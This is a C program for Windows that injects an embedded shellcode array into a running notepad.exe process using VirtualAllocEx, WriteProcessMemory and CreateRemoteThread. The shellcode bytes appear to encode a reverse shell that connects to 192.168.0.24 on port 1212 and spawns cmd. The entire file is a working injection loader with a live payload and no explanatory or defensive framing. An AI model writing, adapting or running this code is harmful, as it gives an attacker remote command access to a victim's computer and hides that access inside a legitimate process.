#include <windows.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <tlhelp32.h>
 
char shellcode[] = 
	"\xfc\xe8\x82\x00\x00\x00\x60\x89\xe5\x31\xc0\x64\x8b\x50"
	"\x30\x8b\x52\x0c\x8b\x52\x14\x8b\x72\x28\x0f\xb7\x4a\x26"
	"\x31\xff\xac\x3c\x61\x7c\x02\x2c\x20\xc1\xcf\x0d\x01\xc7"
	"\xe2\xf2\x52\x57\x8b\x52\x10\x8b\x4a\x3c\x8b\x4c\x11\x78"
	"\xe3\x48\x01\xd1\x51\x8b\x59\x20\x01\xd3\x8b\x49\x18\xe3"
	"\x3a\x49\x8b\x34\x8b\x01\xd6\x31\xff\xac\xc1\xcf\x0d\x01"
	"\xc7\x38\xe0\x75\xf6\x03\x7d\xf8\x3b\x7d\x24\x75\xe4\x58"
	"\x8b\x58\x24\x01\xd3\x66\x8b\x0c\x4b\x8b\x58\x1c\x01\xd3"
	"\x8b\x04\x8b\x01\xd0\x89\x44\x24\x24\x5b\x5b\x61\x59\x5a"
	"\x51\xff\xe0\x5f\x5f\x5a\x8b\x12\xeb\x8d\x5d\x68\x33\x32"
	"\x00\x00\x68\x77\x73\x32\x5f\x54\x68\x4c\x77\x26\x07\xff"
	"\xd5\xb8\x90\x01\x00\x00\x29\xc4\x54\x50\x68\x29\x80\x6b"
	"\x00\xff\xd5\x50\x50\x50\x50\x40\x50\x40\x50\x68\xea\x0f"
	"\xdf\xe0\xff\xd5\x97\x6a\x05\x68\xc0\xa8\x00\x18\x68\x02"
	"\x00\x04\xbc\x89\xe6\x6a\x10\x56\x57\x68\x99\xa5\x74\x61"
	"\xff\xd5\x85\xc0\x74\x0c\xff\x4e\x08\x75\xec\x68\xf0\xb5"
	"\xa2\x56\xff\xd5\x68\x63\x6d\x64\x00\x89\xe3\x57\x57\x57"
	"\x31\xf6\x6a\x12\x59\x56\xe2\xfd\x66\xc7\x44\x24\x3c\x01"
	"\x01\x8d\x44\x24\x10\xc6\x00\x44\x54\x50\x56\x56\x56\x46"
	"\x56\x4e\x56\x56\x53\x56\x68\x79\xcc\x3f\x86\xff\xd5\x89"
	"\xe0\x4e\x56\x46\xff\x30\x68\x08\x87\x1d\x60\xff\xd5\xbb"
	"\xf0\xb5\xa2\x56\x68\xa6\x95\xbd\x9d\xff\xd5\x3c\x06\x7c"
	"\x0a\x80\xfb\xe0\x75\x05\xbb\x47\x13\x72\x6f\x6a\x00\x53"
	"\xff\xd5";
 
unsigned int shellcodeSize = sizeof(shellcode);
 
// Returns PID or 0 on failure
DWORD GetProcessIdByName(const char* procName) {
    DWORD pid = 0;
    HANDLE hSnap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (hSnap == INVALID_HANDLE_VALUE) {
        printf("[!] CreateToolhelp32Snapshot failed (error %lu)\n", GetLastError());
        return 0;
    }
 
    PROCESSENTRY32 pe32 = {0};
    pe32.dwSize = sizeof(PROCESSENTRY32);
 
    if (!Process32First(hSnap, &pe32)) {
        printf("[!] Process32First failed (error %lu)\n", GetLastError());
        CloseHandle(hSnap);
        return 0;
    }
 
    do {
        if (_stricmp(pe32.szExeFile, procName) == 0) {  // case-insensitive
            pid = pe32.th32ProcessID;
            break;
        }
    } while (Process32Next(hSnap, &pe32));
 
    CloseHandle(hSnap);
    return pid;
}
 
int main(void) {
    // 1. Find target process
    DWORD pid = GetProcessIdByName("notepad.exe");
    if (pid == 0) {
        printf("[!] Target process 'notepad.exe' not found.\n");
        return 1;
    }
    printf("[+] Found notepad.exe â†’ PID: %lu\n", pid);
 
    // 2. Open target process
    HANDLE hProc = OpenProcess(PROCESS_ALL_ACCESS, FALSE, pid);
    if (hProc == NULL) {
        printf("[!] OpenProcess failed (error %lu) - probably need admin rights\n", GetLastError());
        return 1;
    }
    printf("[+] Process handle obtained\n");
 
    // 3. Allocate memory in remote process
    LPVOID remoteAddr = VirtualAllocEx(hProc, NULL, shellcodeSize,
                                       MEM_COMMIT | MEM_RESERVE,
                                       PAGE_EXECUTE_READWRITE);
    if (remoteAddr == NULL) {
        printf("[!] VirtualAllocEx failed (error %lu)\n", GetLastError());
        CloseHandle(hProc);
        return 1;
    }
    printf("[+] Allocated %u bytes at 0x%p\n", shellcodeSize, remoteAddr);
 
    // 4. Write shellcode
    SIZE_T bytesWritten;
    if (!WriteProcessMemory(hProc, remoteAddr, shellcode, shellcodeSize, &bytesWritten)) {
        printf("[!] WriteProcessMemory failed (error %lu)\n", GetLastError());
        VirtualFreeEx(hProc, remoteAddr, 0, MEM_RELEASE);
        CloseHandle(hProc);
        return 1;
    }
 
    if (bytesWritten != shellcodeSize) {
        printf("[!] Warning: only wrote %zu of %u bytes\n", bytesWritten, shellcodeSize);
    }
    printf("[+] Shellcode written successfully\n");
 
    // 5. Create remote thread
    HANDLE hThread = CreateRemoteThread(hProc, NULL, 0,
                                        (LPTHREAD_START_ROUTINE)remoteAddr,
                                        NULL, 0, NULL);
    if (hThread == NULL) {
        printf("[!] CreateRemoteThread failed (error %lu)\n", GetLastError());
        VirtualFreeEx(hProc, remoteAddr, 0, MEM_RELEASE);
        CloseHandle(hProc);
        return 1;
    }
    printf("[+] Remote thread created â†’ execution started\n");
 
    // 6. Wait (optional - you can remove or change timeout)
    DWORD waitResult = WaitForSingleObject(hThread, 10 * 1000); // 10 seconds
    if (waitResult == WAIT_OBJECT_0) {
        printf("[+] Thread finished execution\n");
    } else if (waitResult == WAIT_TIMEOUT) {
        printf("[i] Thread still running after 10 seconds\n");
    } else {
        printf("[!] WaitForSingleObject failed (error %lu)\n", GetLastError());
    }
 
    // Cleanup
    CloseHandle(hThread);
    // VirtualFreeEx(hProc, remoteAddr, 0, MEM_RELEASE);  // â† usually commented out for classic shellcode
    CloseHandle(hProc);
 
    printf("[+] Done.\n");
    return 0;
}